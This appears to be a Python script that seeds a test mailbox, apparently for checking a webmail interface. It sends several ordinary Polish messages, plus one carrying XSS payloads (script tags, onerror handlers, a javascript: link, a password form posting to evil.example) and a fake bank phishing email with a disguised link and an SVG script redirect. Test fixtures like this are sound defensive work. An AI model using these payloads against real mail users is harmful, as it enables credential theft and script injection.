import subprocess, time
from email.message import EmailMessage
from email.utils import formatdate
for u in ['alice@test.local','bob@test.local']:
    subprocess.run(['doveadm','expunge','-u',u,'mailbox','*','all'],check=True)
def send(frm, subj, body, html=None):
    m=EmailMessage(); m['From']=frm; m['To']='alice@test.local'; m['Subject']=subj; m['Date']=formatdate(localtime=True)
    m.set_content(body)
    if html: m.add_alternative(html, subtype='html')
    subprocess.run(["sendmail","-f","bob@test.local","alice@test.local"],input=m.as_bytes(),check=True); time.sleep(1.1)
send('"<img src=x onerror=alert(1)>" <bob@test.local>','<script>alert(1)</script> Faktura pilna','Kliknij',
     """<script>alert('xss')</script><p>Kliknij aby zapłacić</p><img src="https://tracker.example/p.gif"><img src=x onerror=alert(2)><a href="javascript:alert(3)">zapłać</a><form action="https://evil.example"><input type=password></form>""")
send('Kasia Nowak <bob@test.local>','Faktura 11/2026 za hosting','W załączeniu faktura za listopad. Termin płatności 14 dni.')
send('Marek <bob@test.local>','Zdjęcia z wyjazdu','Wrzuciłem zdjęcia na dysk, daj znać czy działa link: https://example.com/zdjecia')
send('Kasia Nowak <bob@test.local>','Spotkanie w czwartek','Cześć!\n\nCzy pasuje Ci czwartek o 10:00? Mogę przyjść do biura.\n\nPozdrawiam,\nKasia')
time.sleep(1)
# wiadomość phishingowa do testu interfejsu: link udający bank + SVG udające nagranie
from email.message import EmailMessage as _EM
m=_EM(); m['From']='Bank <powiadomienia@bank-alerty.example>'; m['To']='alice@test.local'; m['Subject']='Blokada konta - pilne'; m['Date']=formatdate(localtime=True)
m.set_content('Zaloguj sie: https://www.bank.pl/logowanie')
m.add_alternative('<p>Twoje konto zostanie zablokowane. <a href="https://evil.example/login">https://www.bank.pl/logowanie</a></p>', subtype='html')
m.add_attachment(b'<svg xmlns="http://www.w3.org/2000/svg"><script>location="https://evil.example"</script></svg>', maintype='text', subtype='plain', filename='nagranie.txt')
subprocess.run(["sendmail","-f","bob@test.local","alice@test.local"],input=m.as_bytes(),check=True); time.sleep(1.5)
